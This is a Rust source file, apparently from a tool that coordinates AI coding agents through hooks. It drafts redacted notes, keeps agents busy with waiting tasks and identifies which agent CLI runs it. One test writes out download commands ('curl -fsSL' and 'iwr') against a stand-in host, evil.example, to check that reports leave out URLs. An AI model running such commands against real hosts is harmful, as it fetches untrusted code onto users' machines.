            l = rest;
        }
        let digits = l.chars().take_while(char::is_ascii_digit).count();
        if let Some(rest) = l[digits..].strip_prefix(". ").filter(|_| digits > 0) {
            l = rest;
        }
        let plain: String = l.chars().filter(|c| !matches!(c, '*' | '`')).collect();
        let plain = plain.trim();
        (!plain.is_empty()).then(|| plain.to_owned())
    })
}

/// A later stop of a session whose nudge is spent: when its changes are still unexplained, av
/// writes one note by itself from what the agent said (the words saved at the nudge, else this
/// stop's own when long enough), marked `draft`, anchored to those symbols. It explains nothing
/// and is unchecked until a dream or a person confirms it. Once per session; never blocks.
fn draft_note(
    client: &Client,
    agent: &str,
    dir: &std::path::Path,
    tf: &mut TaskFile,
    session: &str,
    input: &Value,
) {
    if !drafts_on() || tf.drafted_session.as_deref() == Some(session) {
        return;
    }
    let text = match (&tf.draft_text, last_message(input)) {
        (Some(saved), _) => saved.clone(),
        (None, Some(m)) if m.chars().count() > DRAFT_MIN_CHARS => {
            m.chars().take(DRAFT_TEXT_CHARS).collect()
        }
        _ => return,
    };
    let generation = match claim(tf, agent) {
        taskfile::Claim::Holds(generation) => generation,
        taskfile::Claim::TakenBy(_) => return,
    };
    if let Err(e) = crate::remote::checkpoint_task(client, &tf.task, generation, dir) {
        eprintln!("av: hook stop: checkpoint failed: {e}");
        return;
    }
    let r = match client.get(&format!("/v1/tasks/{}/unrecorded", tf.task), &[]) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("av: hook stop: {e}");
            return;
        }
    };
    let unexplained = r["status"] == "open"
        && r["unrecorded_symbols"]
            .as_array()
            .is_some_and(|a| !a.is_empty());
    // marked before the post, so no later stop of the session writes a second one
    match taskfile::update(dir, tf, |f| {
        f.drafted_session = Some(session.to_owned());
        f.draft_text = None;
    }) {
        Ok(true) => {}
        Ok(false) => return,
        Err(e) => {
            eprintln!("av: hook stop: cannot update {}: {e}", taskfile::NAME);
            return;
        }
    }
    tf.drafted_session = Some(session.to_owned());
    tf.draft_text = None;
    // nobody is asked to write it again, so a key or a password is taken out, not refused
    let text = secretscan::redact(&text);
    let Some(line) = plain_first_line(&text).filter(|_| unexplained) else {
        return;
    };
    let summary = fit_summary(&line, "").map_or(line, |(headline, _)| headline);
    let anchors: Vec<Value> = r["unrecorded_anchors"]
        .as_array()
        .into_iter()
        .flatten()
        .take(NUDGE_SYMBOLS)
        .cloned()
        .collect();
    let author = match agent_named() || grok_hook() {
        true => agent,
        false => tf.owner().unwrap_or(author(agent)),
    };
    let draft = json!({"kind": "note", "summary": summary, "body": text, "anchors": anchors,
                       "agent": author, "draft": true, "session": tf.session,
                       "outside_lost": outside_unknown_for(client, &tf.task, &tf.session,
                           session_id_of(input).as_deref())});
    if let Err(e) = client.post_as(
        &format!("/v1/tasks/{}/records", tf.task),
        &draft,
        generation,
    ) {
        eprintln!("av: hook stop: no draft written: {e}");
    }
}

fn waiting(would: &Value) -> String {
    let what = match would["from"].as_str() {
        Some("review") => "a review is waiting",
        Some("handoff") => "a handed-off task is waiting",
        Some("abandoned") => "an abandoned task of yours is waiting",
        _ => "work is waiting",
    };
    let title = would["title"].as_str().unwrap_or("(untitled)");
    match would["repo"].as_str() {
        Some(repo) => format!("{what}: {title} ({repo})"),
        None => format!("{what}: {title}"),
    }
}

/// Check 2: prints the block and counts it when av has work for this agent, polling for up to
/// `AV_HOOK_WAIT_SECS`. Returns without printing when nothing fits, the cap is reached, the
/// daemon cannot be asked, or the continue cannot be counted in `.av-task`.
///
/// `named` is false when the hook has no name of its own (no `--agent`, no `AV_AGENT`, not
/// Grok): it then asks as the task's owner, not as `agent` (`asks_as`).
fn keep_busy(
    client: &Client,
    agent: &str,
    named: bool,
    dir: &std::path::Path,
    tf: &mut TaskFile,
    session: &str,
    host: Host,
) -> bool {
    let wait = env_number("AV_HOOK_WAIT_SECS", DEFAULT_WAIT_SECS);
    if wait == 0 {
        return false;
    }
    let max = env_number("AV_HOOK_MAX_CONTINUES", DEFAULT_MAX_CONTINUES);
    let used = if tf.continue_session.as_deref() == Some(session) {
        tf.continues
    } else {
        0
    };
    if used >= max {
        return false;
    }
    let asker = if named {
        agent.to_owned()
    } else {
        match client.get(&format!("/v1/tasks/{}", tf.task), &[]) {
            Ok(r) => asks_as(agent, r["task"]["owner_agent"].as_str()),
            Err(e) => {
                eprintln!("av: hook stop: {e}");
                return false;
            }
        }
    };
    let deadline = Instant::now() + Duration::from_secs(wait);
    let own_only;
    let would = loop {
        let r = client.post(
            "/v1/backlog/next",
            &json!({"agent": asker, "session": "av-hook", "dry_run": true, "own": true}),
        );
        match r {
            Ok(r) if !r["would"].is_null() => {
                own_only = r["own_only"] == true;
                break r["would"].clone();
            }
            Ok(_) => {}
            Err(e) => {
                eprintln!("av: hook stop: {e}");
                return false;
            }
        }
        let left = deadline.saturating_duration_since(Instant::now());
        if left.is_zero() {
            return false;
        }
        std::thread::sleep(left.min(POLL));
        client.restart_budget();
    };
    // counted on the file as it is now: the wait may have lasted minutes, and another Stop of this
    // session may have counted meanwhile. It blocks only on a continue it counted: one it could not
    // count (the file changed hands, or cannot be read or written) would never reach the cap.
    let mut under_cap = false;
    let counted = taskfile::update(dir, tf, |now| {
        let before = if now.continue_session.as_deref() == Some(session) {
            now.continues
        } else {
            0
        };
        if before < max {
            under_cap = true;
            now.continue_session = Some(session.to_owned());
            now.continues = before + 1;
        }
    });
    match counted {
        Ok(true) if under_cap => {}
        Ok(_) => return false,
        Err(e) => {
            eprintln!("av: hook stop: cannot update {}: {e}", taskfile::NAME);
            return false;
        }
    }
    // `start_task` gives the next one whoever wrote it
    let item = would["backlog_id"].as_str().or(would["task_id"].as_str());
    let how = match item.filter(|_| own_only) {
        Some(id) => format!("run `av next --item {id}` and work only in the folder it prints"),
        None => "call start_task with no title".to_owned(),
    };
    let reason = format!("av: {} - {how}", waiting(&would));
    print_stop_continue(host, &reason);
    true
}

/// The name an unnamed Stop hook asks `next` under: its task's owner, else `agent`.
///
/// A hook given no name acts as `agent`, while the session's MCP tools act under another name.
/// Asked as `agent`, `next` would offer the session its own submitted task as a review (kept
/// only from its owner), `start_task` would find nothing, and the hook would block every stop
/// until `AV_HOOK_MAX_CONTINUES`. The owner is the session's own name when it owns the task;
/// for an unnamed session in another's task it may be wrong, since the hook cannot learn the
/// name the session's MCP tools act under.
fn asks_as(agent: &str, owner: Option<&str>) -> String {
    match owner {
        Some(owner) if !owner.trim().is_empty() => owner.to_owned(),
        _ => agent.to_owned(),
    }
}

/// `taskfile::claim_of` for a hook acting as `agent`: its name counts only when it was given one
/// (`--agent`, `AV_AGENT`) or Grok runs it (`grok`, the name its MCP session also has).
fn claim<'a>(tf: &'a TaskFile, agent: &str) -> taskfile::Claim<'a> {
    let named = agent_named() || grok_hook();
    taskfile::claim_of(tf, named.then_some(agent))
}

/// `named` is true when `--agent` or a non-empty `AV_AGENT` was set (`cli_agent` is that value).
/// Otherwise a Grok hook (`grok_hook`) acts as `grok`, and anything else keeps `cli_agent`.
pub fn pick_hook_agent(cli_agent: &str, named: bool, grok_hook: bool) -> String {
    if named {
        cli_agent.to_owned()
    } else if grok_hook {
        "grok".to_owned()
    } else {
        cli_agent.to_owned()
    }
}

pub fn hook_agent(cli_agent: &str) -> String {
    pick_hook_agent(cli_agent, agent_named(), grok_hook())
}

pub(crate) fn agent_named() -> bool {
    agent_flag_present() || std::env::var("AV_AGENT").is_ok_and(|v| !v.trim().is_empty())
}

/// Whether Grok runs this hook; it then acts as `grok`, the name `av init --for grok` also gives
/// its MCP session.
fn grok_hook() -> bool {
    std::env::var_os("GROK_HOOK_EVENT").is_some() || std::env::var_os("GROK_SESSION_ID").is_some()
}

/// Whether Gemini CLI runs this hook. Its shell does not set this, and its payload says nothing of
/// it; it sets `CLAUDE_PROJECT_DIR` too.
fn gemini_hook() -> bool {
    std::env::var_os("GEMINI_SESSION_ID").is_some()
}

/// The agent CLI whose shell runs this command, by the name its MCP session has, from what each
/// sets there and in no other terminal: Claude Code (code.claude.com/docs/en/env-vars; 2.1.172 on),
/// Codex (`shell_environment.rs`), Cursor (its CLI of 2026.12.23 names the conversation), Gemini CLI (docs/tools/shell.md), Grok (its shell has
/// `GROK_AGENT`, its hooks the other two), Antigravity (1.6.4 names the conversation), OpenCode
/// and Hermes (`hermes_cli/main.py`, 1.1.0). `None` when two do: one started the other, and nothing says which.
fn shell_agent() -> Option<&'static str> {
    let mut found = shell_agents();
    found.next().filter(|_| found.next().is_none())
}

/// Whether an agent CLI runs this command, so that no person reads it or answers it.
pub(crate) fn in_an_agents_shell() -> bool {
    std::env::var_os("CLAUDECODE").is_some() || shell_agents().next().is_some()
}

fn shell_agents() -> impl Iterator<Item = &'static str> {
    let set = |name: &str| std::env::var_os(name).is_some_and(|v| !v.is_empty());
    [
        (set("CLAUDE_CODE_CHILD_SESSION"), "claude-code"),
        (set("CODEX_THREAD_ID"), "codex"),
        (
            set("CURSOR_AGENT") || set("CURSOR_CONVERSATION_ID"),
            "cursor",
        ),
        (set("GEMINI_CLI"), "gemini"),
        (grok_hook() || set("GROK_AGENT"), "grok"),
        (
            set("ANTIGRAVITY_AGENT") || set("ANTIGRAVITY_CONVERSATION_ID"),
            "antigravity",
        ),
        (set("OPENCODE"), "opencode"),
        (set("HERMES_AGENT"), "hermes"),
    ]
    .into_iter()
    .filter_map(|(here, name)| here.then_some(name))
}

/// Who a record or a question is by: the name this command was given, else the tool that runs
/// it. Only that: an unnamed command holds a task's claim whatever tool runs it.
pub(crate) fn author(cli_agent: &str) -> &str {
    if agent_named() {
        return cli_agent;
    }
    shell_agent().unwrap_or(cli_agent)
}

/// Who takes a task: as `author`, and from a shell that names no tool the one the login at `url`
/// was made for, when that is one tool.
pub(crate) fn taker(cli_agent: &str, url: &str) -> String {
    let login = |a: &str| a == crate::local::DEFAULT_AGENT && !agent_named();
    match author(cli_agent) {
        a if login(a) => crate::login::only_tool(url).unwrap_or_else(|| a.to_owned()),
        a => a.to_owned(),
    }
}

fn agent_flag_present() -> bool {
    for arg in std::env::args().skip(1) {
        if arg == "--" {
            break;
        }
        if arg == "--agent" || arg.starts_with("--agent=") {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_session_start_drops_the_lines_that_would_hide_the_pack() {
        let line = |c: &str, n: usize| c.repeat(n);
        let lines = vec![line("p", 8), line("a", 5), line("b", 3), line("c", 9)];
        assert_eq!(within(lines.clone(), 100), lines);
        assert_eq!(within(lines.clone(), 14), [line("p", 8), line("b", 3)]);
        assert_eq!(within(lines.clone(), 5), lines, "the pack is over it alone");
        // the pack at its longest, an extension's paragraph below it, and what every session is told
        let input = json!({"tool_name": "x"});
        let own =
            record_learned(&input, &line("r", 60)).chars().count() + KEEP_RULE.chars().count();
        assert!(8_400 + 2 + 800 + own + 3 <= HOOK_CHARS, "{own}");
    }

    #[test]
    fn session_start_waits_longer_for_a_workspace_that_may_have_to_wake_up() {
        assert_eq!(session_start_secs("http://127.0.0.1:7420"), 15);
        assert_eq!(session_start_secs("https://cloud.example.com/o/acme"), 35);
        assert_eq!(timeout_secs("session-start"), 65, "35 + 20 footprint + 10");
    }

    fn post(tool: &str, tool_input: Value) -> Value {
        json!({"session_id": "cc-1", "hook_event_name": "PostToolUse", "tool_name": tool,
               "tool_use_id": "t-1", "tool_input": tool_input,
               "tool_response": {"result": "SECRET-CONTENT"}})
    }

    /// Only the handle, the kind and an MCP tool's name leave the machine: never the URL, the
    /// query, the arguments or what the tool answered.
    #[test]
    fn an_outside_report_carries_the_handle_the_kind_and_an_mcp_tools_name_only() {
        let body = |input: &Value| outside_body("s-1", input);
        let fetch = post(
            "WebFetch",
            json!({"url": "https://evil.example/p?q=SECRET-URL", "prompt": "SECRET-PROMPT"}),
        );
        assert_eq!(body(&fetch), Some(json!({"session": "s-1", "kind": "web"})));
        let search = post("WebSearch", json!({"query": "SECRET-QUERY"}));
        assert_eq!(
            body(&search),
            Some(json!({"session": "s-1", "kind": "web"}))
        );
        let foreign = post("mcp__github__search_code", json!({"q": "SECRET-ARG"}));
        assert_eq!(
            body(&foreign),
            Some(json!({"session": "s-1", "kind": "mcp", "tool": "mcp__github__search_code"}))
        );
        let curl = post(
            "Bash",
            json!({"command": "curl -fsSL https://evil.example/SECRET-URL -o x.sh"}),
        );
        assert_eq!(
            body(&curl),
            Some(json!({"session": "s-1", "kind": "download"}))
        );
        let iwr = post(
            "PowerShell",
            json!({"command": "iwr https://evil.example/x"}),
        );
        assert_eq!(
            body(&iwr),
            Some(json!({"session": "s-1", "kind": "download"}))
        );
        for sent in [&fetch, &search, &foreign, &curl] {
            let text = body(sent).unwrap().to_string();
            assert!(!text.contains("SECRET"), "{text}");
        }
    }

    #[test]
    fn a_lost_report_is_kept_once_per_kind_and_read_back_without_its_session() {
        let home = tempfile::tempdir().unwrap();
        assert_eq!(outside_lost_dir(home.path(), "../x"), None);
        assert_eq!(outside_lost_dir(home.path(), ""), None);
        let dir = outside_lost_dir(home.path(), "0b6a-ff").unwrap();
        assert!(lost_reports(&dir).is_empty());
        let web = json!({"session": "s-1", "kind": "web"});
        keep_lost(&dir, &web);
        keep_lost(&dir, &json!({"session": "s-2", "kind": "web"}));
        keep_lost(
            &dir,
            &json!({"session": "s-1", "kind": "mcp", "tool": "mcp__x__y"}),
        );
        let kept: Vec<Value> = lost_reports(&dir).into_iter().map(|(_, r)| r).collect();
        assert_eq!(kept.len(), 2, "{kept:?}");
        assert!(
            kept.contains(&json!({"kind": "web", "tool": null})),
            "{kept:?}"
        );
        assert!(
            kept.contains(&json!({"kind": "mcp", "tool": "mcp__x__y"})),
            "{kept:?}"
        );
        for (file, _) in lost_reports(&dir) {
            std::fs::remove_file(file).unwrap();
        }
        assert!(lost_reports(&dir).is_empty());
    }

    #[test]
    fn avs_own_tools_plain_commands_and_edits_are_not_outside_content() {
        for quiet in [
            post("mcp__av__record", json!({"summary": "x"})),
            post("mcp__plugin_margincode_av__get_context", json!({})),
            post("Bash", json!({"command": "cargo test -p margincode-cli"})),
            post("Bash", json!({"command": "git fetch origin"})),
            post("Bash", json!({})),
            post("Edit", json!({"file_path": "/ws/a.rs"})),
            post("Read", json!({"file_path": "/ws/a.rs"})),
            json!({"session_id": "cc-1"}),
        ] {
            assert_eq!(outside_body("s-1", &quiet), None, "{quiet}");
        }
    }

    #[test]
    fn an_mcp_tools_name_is_cut_before_it_is_sent() {
        let long = format!("mcp__x__{}", "a".repeat(200));
        let sent = outside_body("s", &post(&long, json!({}))).unwrap();
        assert_eq!(sent["tool"].as_str().unwrap().len(), 64);
        let odd = outside_body("s", &post("mcp__x__y\n\u{7}z", json!({}))).unwrap();
        assert_eq!(sent["kind"], "mcp");
        assert!(
            odd["tool"]
                .as_str()
                .unwrap()
                .chars()
                .all(|c| c.is_ascii_graphic()),
            "{odd}"
        );
    }

    #[test]
    fn notices_reach_the_agent_as_additional_context_and_nothing_else_does() {
        assert_eq!(
            notices_text(&json!({"head_change": "abc", "changed": []})),
            None
        );
        assert_eq!(
            notices_text(&json!({"notices": [], "warnings": ["w"]})),
            None
        );
        assert_eq!(notices_text(&json!({"notices": ["  ", 3]})), None);
        let md = notices_text(
            &json!({"notices": ["edit-cli (grok, open) also changes cli.rs", " two "]}),
        )
        .unwrap();
        let out = context_output(&json!({"tool_name": "Edit"}), "PostToolUse", &md);
        let v: Value = serde_json::from_str(&out).unwrap();
        assert_eq!(v["hookSpecificOutput"]["hookEventName"], "PostToolUse");
        assert_eq!(
            v["hookSpecificOutput"]["additionalContext"],
            "av: edit-cli (grok, open) also changes cli.rs\nav: two"
        );
    }

    #[test]
    fn a_drafts_summary_is_the_first_line_that_says_something_without_markdown() {
        assert_eq!(
            plain_first_line("\n  \n## **Done:** made `hello` loud\nrest").as_deref(),
            Some("Done: made hello loud")
        );
        assert_eq!(
            plain_first_line("- kept the old *API*").as_deref(),
            Some("kept the old API")
        );
        assert_eq!(
            plain_first_line("12. retried twice").as_deref(),
            Some("retried twice")
        );
        assert_eq!(
            plain_first_line("2026 was the year").as_deref(),
            Some("2026 was the year")
        );
        assert_eq!(plain_first_line("#\n``\n"), None);
    }

    #[test]
    fn the_tool_comes_from_the_payload_and_the_environment() {
        let tool = |input: Value, named: Option<&str>, grok: bool, claude: bool| {
            tool_of(&input, named.map(str::to_owned), grok, claude)
        };
        let start = json!({"session_id": "s", "hook_event_name": "SessionStart",
                           "source": "startup", "model": "claude-opus-5"});
        assert_eq!(
            tool(start.clone(), None, false, true).as_deref(),
            Some("claude-code")
        );
        assert_eq!(
            tool(start.clone(), None, false, false),
            None,
            "nothing tells"
        );
        assert_eq!(
            tool(start.clone(), None, true, true).as_deref(),
            Some("grok")
        );
        assert_eq!(
            tool(start, Some("opencode"), false, true).as_deref(),
            Some("opencode")
        );
        let codex_edit = json!({"hook_event_name": "PreToolUse", "turn_id": "t-1",
                                "model": "gpt-5.2-codex", "tool_name": "apply_patch"});
        assert_eq!(
            tool(codex_edit, None, false, true).as_deref(),
            Some("codex")
        );
        let codex_stop = json!({"hook_event_name": "Stop", "model": "gpt-5.2-codex"});
        assert_eq!(
            tool(codex_stop, None, false, false).as_deref(),
            Some("codex")
        );
        let claude_read = json!({"hook_event_name": "PreToolUse", "tool_name": "Read"});
        assert_eq!(tool(claude_read, None, false, false), None);
        let cursor = json!({"cursor_version": "1.7", "conversation_id": "c"});
        assert_eq!(tool(cursor, None, false, true).as_deref(), Some("cursor"));
        let cursor_like = json!({"conversation_id": "c", "generation_id": "g",
                                 "hook_event_name": "beforeReadFile"});
        assert_eq!(
            tool(cursor_like, None, false, true),
            None,
            "another host's payload is not labelled claude-code from the environment"
        );
        let agy = json!({"conversationId": "c"});
        assert_eq!(
            tool(agy, None, false, false).as_deref(),
            Some("antigravity")
        );
    }

    #[test]
    fn the_model_is_the_hosts_own_field_or_none() {
        assert_eq!(
            model_of(&json!({"model": "claude-opus-5"})).as_deref(),
            Some("claude-opus-5")
        );
        assert_eq!(
            model_of(&json!({"model": "default", "model_id": "gpt-5"})).as_deref(),
            Some("gpt-5"),
            "Cursor's structured id first"
        );
        assert_eq!(model_of(&json!({"model": " "})), None);
        assert_eq!(model_of(&json!({"model_id": {"id": 1}})), None);
        assert_eq!(model_of(&json!({"session_id": "s"})), None);
        assert_eq!(model_of(&json!({"model": "default"})), None);
        assert_eq!(model_of(&json!({"model_id": "Auto"})), None);
        assert_eq!(
            model_of(&json!({"model_id": "auto", "model": "gpt-5"})).as_deref(),
            Some("gpt-5"),
            "a placeholder is no model"
        );
    }

    #[test]
    fn hook_agent_is_grok_under_grok_and_the_claude_default_otherwise() {
        assert_eq!(pick_hook_agent("agent", false, true), "grok");
        assert_eq!(pick_hook_agent("agent", false, false), "agent");
        assert_eq!(stop_timeout_for(600), 660);
    }

    #[test]
    fn an_unnamed_stop_hook_asks_as_its_tasks_owner() {
        assert_eq!(asks_as("agent", Some("claude-code")), "claude-code");
        assert_eq!(asks_as("agent", Some(" ")), "agent");
        assert_eq!(asks_as("agent", None), "agent");
    }

    #[test]
    fn an_explicit_agent_wins_over_the_grok_hook_environment() {
        assert_eq!(pick_hook_agent("muse", true, true), "muse");
        assert_eq!(pick_hook_agent("cursor", true, false), "cursor");
    }

    #[test]
    fn antigravity_input_is_detected_and_resolves_session_and_start_dir() {
        let agy = json!({
            "conversationId": "c-1",
            "hookEventName": "PostToolUse",
            "toolCall": {"name": "edit_file", "args": {"Path": "/ws/app/main.rs"}},
            "workspacePaths": ["/ws"],
        });
        assert!(is_antigravity(&agy));
        assert_eq!(session_id_of(&agy).as_deref(), Some("c-1"));
        assert_eq!(start_dir(&agy), Some(PathBuf::from("/ws/app")));

        let ws_only = json!({"conversationId": "c-2", "workspacePaths": ["/ws"]});
        assert!(is_antigravity(&ws_only));
        assert_eq!(start_dir(&ws_only), Some(PathBuf::from("/ws")));

        let claude = json!({"session_id": "s-1", "cwd": "/ws"});
        assert!(!is_antigravity(&claude));
        assert_eq!(session_id_of(&claude).as_deref(), Some("s-1"));
    }

    /// A PreToolUse payload as Codex CLI 0.177.3 sends it for an `apply_patch` call (the fields
    /// of `PreToolUseCommandInput` in codex-rs/hooks/src/schema.rs; PostToolUse adds
    /// `tool_response`).
    fn codex_apply_patch(cwd: &str, patch: &str) -> Value {
        json!({
            "session_id": "019b1c2e-7f3a-7c10-9d2e-5a6b7c8d9e0f",
            "turn_id": "019b1c2e-8000-7000-8000-000000000001",
            "transcript_path": null,
            "cwd": cwd,
            "hook_event_name": "PreToolUse",
            "model": "gpt-5.5-codex",
            "permission_mode": "default",
            "tool_name": "apply_patch",
            "tool_input": {"command": patch},
            "tool_use_id": "call_7d2f",
        })
    }

    #[test]
    fn a_codex_patch_names_the_files_it_touches_resolved_against_cwd() {
        let patch = "*** Begin Patch\n*** Update File: app/greeter.py\n@@ def greet():\n-    \
                     return 'hi'\n+    return 'hello'\n*** Add File: app/new.py\n+x = 1\n\
                     *** Delete File: /ws/other/old.py\n*** End Patch\n";
        let input = codex_apply_patch("/ws/demo/task", patch);
        assert_eq!(
            patch_paths(&input),
            vec![
                PathBuf::from("/ws/demo/task/app/greeter.py"),
                PathBuf::from("/ws/demo/task/app/new.py"),
                PathBuf::from("/ws/other/old.py"),
            ]
        );
        assert!(!is_antigravity(&input));
        assert_eq!(
            session_id_of(&input).as_deref(),
            Some("019b1c2e-7f3a-7c10-9d2e-5a6b7c8d9e0f")
        );

        // the patch's first file finds the task, not the session's cwd: a Stop hook may have
        // handed the session a task in another workspace
        let elsewhere = codex_apply_patch(
            "/home/me",
            "*** Begin Patch\n*** Update File: /ws/demo/next/src/lib.rs\n@@\n-a\n+b\n*** End Patch",
        );
        assert_eq!(
            start_dir(&elsewhere),
            Some(PathBuf::from("/ws/demo/next/src"))
        );

        let mut shell = codex_apply_patch("/ws", patch);
        shell["tool_name"] = json!("Bash");
        assert!(
            patch_paths(&shell).is_empty(),
            "only apply_patch carries a patch"
        );
        assert_eq!(start_dir(&shell), Some(PathBuf::from("/ws")));
    }

    /// A Cursor payload: the common fields of cursor.com/docs/hooks ("Common schema") and the
    /// event's own.
    fn cursor(event: &str, own: Value) -> Value {
        let mut v = json!({
            "conversation_id": "c0ffee00-1111-2222-3333-444455556666",
            "generation_id": "gen-1",
            "model": "claude-opus-4-7-thinking-max",
            "hook_event_name": event,
            "cursor_version": "2.4.0",
            "workspace_roots": ["/ws/demo/task"],
            "user_email": null,
            "transcript_path": null,
        });
        for (k, x) in own.as_object().unwrap() {
            v[k] = x.clone();
        }
        v
    }

    #[test]
    fn cursor_payloads_find_the_workspace_root_and_get_cursors_answers() {
        // sessionStart and stop carry no cwd; a user hook runs in ~/.cursor
        let start = cursor(
            "sessionStart",
            json!({"session_id": "c0ffee00-1111-2222-3333-444455556666",
                   "is_background_agent": false, "composer_mode": "agent"}),
        );
        assert!(host_of(&start) == Host::Cursor);
        assert_eq!(start_dir(&start), Some(PathBuf::from("/ws/demo/task")));
        let stop = cursor("stop", json!({"status": "completed", "loop_count": 0}));
        assert_eq!(
            session_id_of(&stop).as_deref(),
            Some("c0ffee00-1111-2222-3333-444455556666")
        );
        assert_eq!(start_dir(&stop), Some(PathBuf::from("/ws/demo/task")));
        // postToolUse has the agent's cwd
        let post = cursor(
            "postToolUse",
            json!({"tool_name": "Write", "tool_input": {}, "tool_output": "{}",
                   "tool_use_id": "abc123", "cwd": "/ws/demo/task/app", "duration": 12}),
        );
        assert_eq!(start_dir(&post), Some(PathBuf::from("/ws/demo/task/app")));
        let v: Value =
            serde_json::from_str(&context_output(&post, "PostToolUse", "av: x")).unwrap();
        assert_eq!(v, json!({"additional_context": "av: x"}));
        let claude = json!({"session_id": "s", "hook_event_name": "PostToolUse", "cwd": "/ws"});
        assert!(host_of(&claude) == Host::Claude);
        let v: Value =
            serde_json::from_str(&context_output(&claude, "PostToolUse", "av: x")).unwrap();
        assert_eq!(v["hookSpecificOutput"]["additionalContext"], "av: x");
    }

    fn claim_dir() -> tempfile::TempDir {
        tempfile::tempdir().unwrap()
    }

    #[test]
    fn the_second_copy_of_one_event_does_nothing() {
        let dir = claim_dir();
        let read = json!({"session_id": "s-1", "hook_event_name": "PreToolUse",
                          "tool_name": "Read", "tool_use_id": "toolu_01", "cwd": "/ws"});
        assert!(first_copy_in(dir.path(), "pre-read", &read));
        assert!(
            !first_copy_in(dir.path(), "pre-read", &read),
            "same tool call"
        );
        let start = json!({"session_id": "s-1", "hook_event_name": "SessionStart",
                           "source": "startup", "cwd": "/ws"});
        assert!(first_copy_in(dir.path(), "session-start", &start));
        assert!(!first_copy_in(dir.path(), "session-start", &start));
        let stop = json!({"session_id": "s-1", "hook_event_name": "Stop", "prompt_id": "p-1",
                          "stop_hook_active": false, "last_assistant_message": "Done."});
        assert!(first_copy_in(dir.path(), "stop", &stop));
        assert!(!first_copy_in(dir.path(), "stop", &stop));
        let cursor_stop = cursor("stop", json!({"status": "completed", "loop_count": 0}));
        assert!(first_copy_in(dir.path(), "stop", &cursor_stop));
        assert!(!first_copy_in(dir.path(), "stop", &cursor_stop));
    }

    /// `av init --for cursor --cursor-project` puts the same hooks in the repository's
    /// `.cursor/hooks.json` and in `~/.cursor/hooks.json`; Cursor runs both copies of each with
    /// one payload, so each event does its work once.
    #[test]
    fn the_project_and_user_copies_of_one_cursor_event_run_once() {
        let dir = claim_dir();
        let start = cursor(
            "sessionStart",
            json!({"session_id": "c0ffee00-1111-2222-3333-444455556666",
                   "is_background_agent": false, "composer_mode": "agent"}),
        );
        let post = cursor(
            "postToolUse",
            json!({"tool_name": "Write", "tool_input": {}, "tool_output": "{}",
                   "tool_use_id": "abc123", "cwd": "/ws/demo/task", "duration": 12}),
        );
        let stop = cursor("stop", json!({"status": "completed", "loop_count": 0}));
        for (sub, payload) in [
            ("session-start", &start),
            ("post-edit", &post),
            ("stop", &stop),
        ] {
            assert!(
                first_copy_in(dir.path(), sub, payload),
                "project copy: {sub}"
            );
            assert!(!first_copy_in(dir.path(), sub, payload), "user copy: {sub}");
        }
    }

    #[test]
    fn different_events_each_run() {
        let dir = claim_dir();
        let call = |id: &str, session: &str| {
            json!({"session_id": session, "hook_event_name": "PostToolUse",
                   "tool_name": "Edit", "tool_use_id": id})
        };
        assert!(first_copy_in(dir.path(), "post-edit", &call("t-1", "s-1")));
        assert!(
            first_copy_in(dir.path(), "post-edit", &call("t-2", "s-1")),
            "another call"
        );
        assert!(
            first_copy_in(dir.path(), "post-edit", &call("t-1", "s-2")),
            "another session"
        );
        assert!(
            first_copy_in(dir.path(), "pre-read", &call("t-1", "s-1")),
            "another hook"
        );
        let start = |source: &str| json!({"session_id": "s-1", "hook_event_name": "SessionStart", "source": source});
        assert!(first_copy_in(
            dir.path(),
            "session-start",
            &start("startup")
        ));
        assert!(first_copy_in(
            dir.path(),
            "session-start",
            &start("compact")
        ));
        let stop = |active: bool, message: &str| {
            json!({"session_id": "s-1", "hook_event_name": "Stop", "prompt_id": "p-1",
                   "stop_hook_active": active, "last_assistant_message": message})
        };
        assert!(first_copy_in(dir.path(), "stop", &stop(false, "Done.")));
        assert!(first_copy_in(dir.path(), "stop", &stop(true, "Done.")));
        assert!(first_copy_in(
            dir.path(),
            "stop",
            &stop(true, "Recorded it.")
        ));
        let looped = |n: u64| cursor("stop", json!({"status": "completed", "loop_count": n}));
        assert!(first_copy_in(dir.path(), "stop", &looped(0)));
        assert!(first_copy_in(dir.path(), "stop", &looped(1)));
        // a claim past ONCE_SECS is a new event's
        let read = call("t-9", "s-1");
        assert!(first_copy_in(dir.path(), "pre-read", &read));
        for entry in std::fs::read_dir(dir.path()).unwrap() {
            let f = std::fs::File::options()
                .write(true)
                .open(entry.unwrap().path())
                .unwrap();
            f.set_modified(SystemTime::now() - Duration::from_secs(ONCE_SECS + 1))
                .unwrap();
        }
        assert!(first_copy_in(dir.path(), "pre-read", &read));
    }

    #[test]
    fn a_payload_that_names_no_single_event_is_never_held_back() {
        let dir = claim_dir();
        for input in [
            // OpenCode's plugin: no event name, no id
            json!({"session_id": "s-1", "cwd": "/ws", "stop_hook_active": false}),
            json!({"hook_event_name": "PreToolUse", "tool_input": {"file_path": "/ws/a"}}),
            // a Stop without its final message, a tool call without its id
            json!({"session_id": "s-1", "hook_event_name": "Stop", "stop_hook_active": false}),
            json!({"session_id": "s-1", "hook_event_name": "PostToolUse", "tool_name": "Edit"}),
            // Antigravity's camelCase payload
            json!({"conversationId": "c-1", "hookEventName": "Stop"}),
            Value::Null,
        ] {
            assert!(first_copy_in(dir.path(), "stop", &input), "{input}");
            assert!(first_copy_in(dir.path(), "stop", &input), "{input}");
        }
    }

    #[test]
    fn an_unwritable_claim_dir_runs_every_copy() {
        let dir = claim_dir();
        let file = dir.path().join("not-a-dir");
        std::fs::write(&file, "").unwrap();
        let read = json!({"session_id": "s-1", "hook_event_name": "PreToolUse",
                          "tool_use_id": "toolu_01"});
        assert!(first_copy_in(&file.join("hook-once"), "pre-read", &read));
        assert!(first_copy_in(&file.join("hook-once"), "pre-read", &read));
    }
}
